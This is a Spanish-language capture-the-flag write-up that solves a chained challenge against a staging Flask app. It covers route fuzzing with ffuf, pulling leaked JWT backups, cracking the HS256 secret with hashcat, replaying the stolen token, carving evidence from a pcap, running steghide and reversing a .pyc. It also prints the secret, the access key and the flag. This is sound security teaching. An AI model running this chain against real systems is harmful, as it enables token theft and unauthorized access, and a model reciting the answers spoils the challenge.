**🌐 [English](README.md) · Español**

# 09 · Auditoría Final: Fallos encadenados

> Aquí no hay un único fallo — solo una docena de atajos «pequeños» que, apilados, te entregan el edificio entero.

| | |
|---|---|
| **Táctica** | Impact (TA0040) |
| **Técnica** | T1550 — Use Alternate Authentication Material |
| **Dificultad** | Medio |
| **Puntos** | 75 |
| **Autora** | Paula Romero ([PaulaR17](https://github.com/PaulaR17)) |

![cover](./cover.jpg)

## Escenario

Este es el reto final de **Dark Protocol**. El informe forense sobre tu mesa es contundente: la brecha **no** fue un ataque externo sofisticado. Fue una *cadena* de malos hábitos acumulados durante el trabajo de staging y auditoría — un gateway expuesto que nadie relacionó, copias de seguridad de sesión olvidadas, un secreto de firma reutilizado entre componentes y evidencias internas distribuidas fuera de los canales adecuados.

Tu trabajo como auditor/a de cierre es **reconstruir todo el hilo** de principio a fin y recuperar la prueba definitiva. Cada eslabón de la cadena corresponde a una de las técnicas que ya has practicado en este CTF — así que piensa en esto como el examen final.

El único briefing que tienes es una nota corta que dejó el auditor anterior: [`./challenge/nota_auditor.txt`](./challenge/nota_auditor.txt).

## Qué se te entrega

```
./challenge/
├── nota_auditor.txt        # nota de cierre del auditor (en español)
└── final_audit_web.zip     # la aplicación web de staging (Flask)
```

Al descomprimir `final_audit_web.zip` aparece una pequeña aplicación Flask — este es el objetivo en vivo que atacarías por HTTP:

```
final_audit_web/app/
├── app.py                  # todas las rutas + lógica JWT están aquí
├── requirements.txt
├── Dockerfile
├── static/
│   ├── exports/transfer_2026.pcapng   # la exportación que buscas
│   └── ...
└── templates/              # index, gateway, portal, señuelos...
```

### La nota del auditor

`nota_auditor.txt` está en español. El resumen:

> *El incidente no fue una intrusión directa sino una acumulación de decisiones tomadas por comodidad durante las pruebas de staging. Para acelerar la validación interna, algunos componentes **compartían mecanismos de autenticación** que nunca debían coexistir fuera de ese entorno. Aunque el acceso se mantuvo limitado, **la reutilización de esos elementos acabó propagándose a otros artefactos** generados durante la auditoría. Revisa cuidadosamente cualquier evidencia generada en ese período, y no des por sentado que cada componente estaba protegido de forma independiente.*

Lee entre líneas: **un secreto se reutiliza en más de un componente.** Guárdalo en mente — importa dos veces.

## Reconocimiento

La página principal (`/`) presume de que el servicio «no está indexado ni documentado» y no expone rutas navegables. No hay enlaces que seguir, así que enumeramos.

### `robots.txt` — el mapa que nadie quería publicar

`robots.txt` es el lugar clásico donde se filtran rutas «secretas», porque los administradores listan lo que *no* quieren que se indexe. La aplicación sirve esto (desde `app.py`):

```http
GET /robots.txt HTTP/1.1
```

```
User-agent: *
Disallow: /gateway/
Disallow: /gateway/api/
Disallow: /gateway/exports/
Disallow: /backup/
Disallow: /private/
Disallow: /admin/
Disallow: /old/
```

`/admin/`, `/backup/`, `/private/`, `/old/` son señuelos (403 / 404 / 410 / redirección). La interesante es **`/gateway/`**.

### Fuerza bruta en las rutas sin enlace

Incluso sin `robots.txt`, puedes encontrarlas con una lista de palabras. `ffuf` contra la raíz muestra `/gateway/` y similares:

```bash
ffuf -u http://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
     -mc 200,301,302,401,403 -recursion -recursion-depth 2
```

`/gateway/` devuelve **200** aunque nada enlace a ella — un «gateway de auditoría» interno que quedó accesible. Sus cabeceras de respuesta prácticamente te saludan:

```http
X-Gateway-Interface: internal-api
X-Legacy-Components: session-store
```

«Legacy session store» → hay artefactos de sesión antiguos por ahí.

### Enumeración de la API del gateway

Al hacer fuzzing bajo `/gateway/api/` (y leer `/gateway/api/info`, que admite `legacy_session_artifacts: present, cleanup: pending`) aparecen dos ficheros olvidados:

| Endpoint | Qué es |
|---|---|
| `/gateway/api/session.bak` | una **copia de seguridad de sesión de staging** — la pista real |
| `/gateway/api/session.old` | un **señuelo** — ámbito incorrecto/legado, un callejón sin salida |

`.bak` y `.old` son exactamente los sufijos de copia de seguridad generados automáticamente sobre los que avisa la página `gateway.html`. Ambos son «artefactos de sesión olvidados» de manual.

## Solución paso a paso

### 1. Obtener los dos tokens de sesión

```bash
curl -s http://TARGET/gateway/api/session.bak
curl -s http://TARGET/gateway/api/session.old
```

`session.bak` devuelve la pista buena:

```json
{
  "source": "staging-backup",
  "type": "jwt",
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYXVkaXQiLCJzY29wZSI6ImdhdGV3YXlfZXhwb3J0IiwiaWF0IjoxNzcwMDAwMDAwLCJleHAiOjE3NzAwMjE2MDAsImF1ZCI6ImdhdGV3YXkiLCJpc3MiOiJhdWRpdC1waXBlbGluZSJ9.8bQq-ACsMwM9fTJo816mTsrBlXkF5F0tb3SB4mKbJE0",
  "note": "Artefacto de sesión encontrado en staging. No debería estar expuesto."
}
```

> El segmento de firma se recalcula cada vez que arranca la aplicación (el payload usa el reloj del servidor), por lo que el token exacto que recibas será diferente. Lo que permanece constante es el **secreto**, el **algoritmo** y el **`scope`** — y eso es lo único que importa aquí.

### 2. Decodificar el JWT (y detectar el señuelo)

Un JWT tiene tres partes en Base64URL: `header.payload.signature`. Decodifica las dos primeras — no necesitas el secreto para *leerlas*:

```python
import base64, json
def part(seg):
    seg += "=" * (-len(seg) % 4)
    return json.loads(base64.urlsafe_b64decode(seg))

tok = "eyJhbGciOiJIUzI1NiIs...8bQq-ACsMwM9fTJo816mTsrBlXkF5F0tb3SB4mKbJE0"
h, p, _ = tok.split(".")
print(part(h))   # {'alg': 'HS256', 'typ': 'JWT'}
print(part(p))   # ver abajo
```

**Payload de `session.bak`:**

```json
{"user": "audit", "scope": "gateway_export", "iat": 1770000000, "exp": 1770021600, "aud": "gateway", "iss": "audit-pipeline"}
```

**Payload de `session.old` (el señuelo):**

```json
{"user": "audit", "scope": "legacy_readonly", "iat": 1766544000, "exp": 1770003600, "aud": "gateway", "iss": "legacy-session-store"}
```

El señuelo se delata a sí mismo: `scope: legacy_readonly` e `iss: legacy-session-store`. El portal de exportación exige `scope: gateway_export`, así que `.old` nunca puede funcionar — y además está firmado con un *secreto diferente*, por lo que incluso si lo rompieras no llegarías a ningún lado. Quédate con `session.bak` (`scope: gateway_export`, `alg: HS256`).

### 3. Crackear el secreto de firma HS256

La cabecera dice `HS256` — una firma simétrica con clave de un **único secreto compartido**. Si ese secreto es débil, podemos recuperarlo offline y confiar plenamente en el token. El modo **16500** de `hashcat` hace exactamente esto: trata el JWT completo como el hash y aplica fuerza bruta a la clave.

```bash
echo 'eyJhbGciOiJIUzI1NiIs...8bQq-ACsMwM9fTJo816mTsrBlXkF5F0tb3SB4mKbJE0' > jwt.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
```

Cae en segundos:

```
nwstaging12
```

El secreto es **`nwstaging12`**. **Guárdalo** — y fíjate en el nombre: *staging*. (No necesitas volver a firmar el token para continuar; `session.bak` ya es un token `gateway_export` perfectamente válido. El crackeo importa porque la nota advertía que este secreto está *reutilizado en otro sitio*.)

### 4. Acceder al portal de exportación y descargar la captura

`/gateway/exports/` devuelve un 403 «protegido», pero la página apunta a **`/gateway/exports/portal`** — un formulario que acepta un JWT, lo valida en el servidor (firma + `aud=gateway` + `scope=gateway_export` + no expirado), y si tiene éxito transmite el fichero:

```bash
TOKEN="<el token de session.bak>"
curl -s -X POST http://TARGET/gateway/exports/portal \
     --data-urlencode "token=$TOKEN" \
     -o transfer_2026.pcapng
```

Este es el núcleo de **T1550 — Use Alternate Authentication Material**: nunca supimos una contraseña. Presentamos un *token robado*, y el gateway nos dejó salir con `transfer_2026.pcapng`. (También hay una descarga directa protegida con `Bearer` en `/gateway/exports/transfer_2026.pcapng` que acepta el mismo token vía `Authorization: Bearer …` — cualquiera de las dos rutas funciona.)

### 5. Extraer la evidencia del pcap

Abre la captura en Wireshark y busca el paquete que desentona — un **HTTP POST** grande que transporta una «transferencia de evidencias» interna:

```http
POST /upload HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: audit-transfer/1.3
Content-Type: application/octet-stream
X-Archive-Note: visual evidence container
Content-Length: 1108896
```

Clic derecho → **Follow → TCP Stream**, cambia a la dirección cliente→servidor y extrae **solo el cuerpo de la petición** (todo lo que hay después de la línea en blanco que sigue a las cabeceras). Guárdalo como `body.txt`.

El cuerpo empieza con `/9j/4AAQSkZJRg…` — el inconfundible prefijo Base64 de un JPEG (`FF D8 FF E0`). La cabecera `X-Archive-Note: visual evidence container` es la pista: es una imagen.

```bash
base64 -d body.txt > img.jpg
file img.jpg          # JPEG image data, 1536 x 1024
```

> Si prefieres no usar la interfaz gráfica de Wireshark, el cuerpo puede reconstruirse por programa (parseando los Enhanced Packet Blocks del pcapng, reconstruyendo el stream TCP cliente→servidor, cortando `Content-Length` bytes tras el límite de cabeceras y luego decodificando en Base64). De cualquier forma llegas al mismo JPEG de 831.672 bytes.

### 6. Esteganografía — reutiliza el secreto

Abre `img.jpg`. Es solo una imagen; nada visualmente útil. Ahora recuerda la advertencia del auditor de que **un secreto se reutilizó entre componentes**. El secreto que crackeaste del JWT — `nwstaging12` — es también la contraseña de steghide:

```bash
steghide extract -sf img.jpg -p 'nwstaging12'
# wrote extracted data to "runtime_cache.bin".
```

Aparece **`runtime_cache.bin`**. (Este es el punto central de la nota: el secreto del JWT y la contraseña de stego son el *mismo string*. Un secreto filtrado, dos desbloqueos.)

### 7. Analizar `runtime_cache.bin` para encontrar la clave de acceso

`runtime_cache.bin` es un artefacto de Python (un `.pyc` compilado). Ejecútalo:

```bash
python runtime_cache.bin
# Access key: _
```

Pide una clave. Descompílalo (o simplemente lee el desensamblado) para ver cómo comprueba la entrada:

```bash
pip install decompyle3      # o uncompyle6 / pycdc
decompyle3 runtime_cache.bin
```

```python
import hashlib, sys
# ...
if hashlib.md5(user_input.encode()).hexdigest() == "<fixed md5 hash>":
    unlock()        # escribe final_payload.zip
else:
    print("Denied.")
```

Compara **`md5(input)`** con un hash fijo. Es el mismo truco de reversión de MD5 de antes en el CTF — la clave esperada sigue la convención de nomenclatura obvia de la auditoría. La clave es:

```
AUDIT-2026-FINAL
```

### 8. Desbloquear el payload final

```bash
python runtime_cache.bin
# Access key: AUDIT-2026-FINAL
# [+] Generated final_payload.zip

unzip final_payload.zip
cat flag.txt
```

Y ahí está la prueba al final del hilo.

## Flag

```
flag{D4rk_Pr070_K0l_EnD3d}
```

### Cómo encadena todo el CTF

Este reto final repasa deliberadamente los mejores momentos de Dark Protocol — cada eslabón es una técnica de un reto anterior:

- **Staging expuesto / rutas sin enlace** → como el reto **#2** (encuentra lo que nadie indexó).
- **Abuso de JWT — secreto HS256 débil** → como el reto **#5** (crackea y reutiliza material de autenticación alternativo).
- **Reconstrucción de PCAP** → como el reto **#7** (extrae un fichero del tráfico de red).
- **Esteganografía** → como los retos **#3 / #8** (un payload protegido con contraseña oculto en una imagen).
- **Reversión de `.pyc` / MD5** → como el reto **#6** (recupera una clave de una comparación compilada).

Nueve retos, una cadena. Este es el examen final.

## Lección defensiva

- **Los problemas pequeños se amplifican.** Ninguno de estos por separado — un gateway sin enlace, un fichero `.bak`, un secreto débil, un POST interno — es «crítico» por sí solo. Encadenados, son un compromiso total. Modela las amenazas sobre la *combinación*, no sobre cada hallazgo de forma aislada.
- **Nunca reutilices un secreto entre entornos o componentes.** Un solo string (`nwstaging12`) firmó el JWT *y* protegió el payload esteganográfico. Recuperarlo una vez desbloqueó dos etapas. Delimita los secretos por componente y por entorno, y **rotalos** — especialmente cualquier cosa que haya pasado por staging.
- **Elimina los artefactos de staging y las sesiones olvidadas.** `session.bak` / `session.old` nunca deberían salir a producción. Elimina los sufijos de copia de seguridad/temporales (`.bak`, `.old`, `~`, `.swp`) en CI, y no dejes servicios «internos y sin enlace» accesibles — *sin enlace no es control de acceso*.
- **El material de autenticación alternativo elude las contraseñas por completo.** Un token robado o filtrado equivale a la contraseña que sustituye (T1550). Mantén la vida útil de los tokens corta, valida `aud`/`scope`/`exp` de forma estricta (esta aplicación lo hace), y **monitoriza las transferencias internas y de salida** — ese POST grande y solitario a `/upload` era la brecha a plena vista.

## Herramientas

| Herramienta | Finalidad |
|---|---|
| `ffuf` | Fuerza bruta en rutas sin enlace (`/gateway/`, `/gateway/api/*`) |
| `curl` | Acceder a endpoints, obtener tokens, interactuar con el portal de exportación |
| `python` (`base64`, `json`, `hashlib`) | Decodificar partes del JWT, decodificar la imagen en Base64, analizar la comprobación MD5 |
| `hashcat -m 16500` | Crackear el secreto de firma HS256 del JWT con `rockyou.txt` |
| Wireshark | Localizar el HTTP POST y seguir el TCP Stream para extraer el cuerpo |
| `base64` | Decodificar el cuerpo extraído para obtener un JPEG |
| `steghide` | Extraer `runtime_cache.bin` de la imagen usando el secreto reutilizado |
| `decompyle3` / `uncompyle6` | Descompilar el `.pyc` para recuperar la comprobación de la clave de acceso |
| `unzip` | Abrir `final_payload.zip` para leer `flag.txt` |
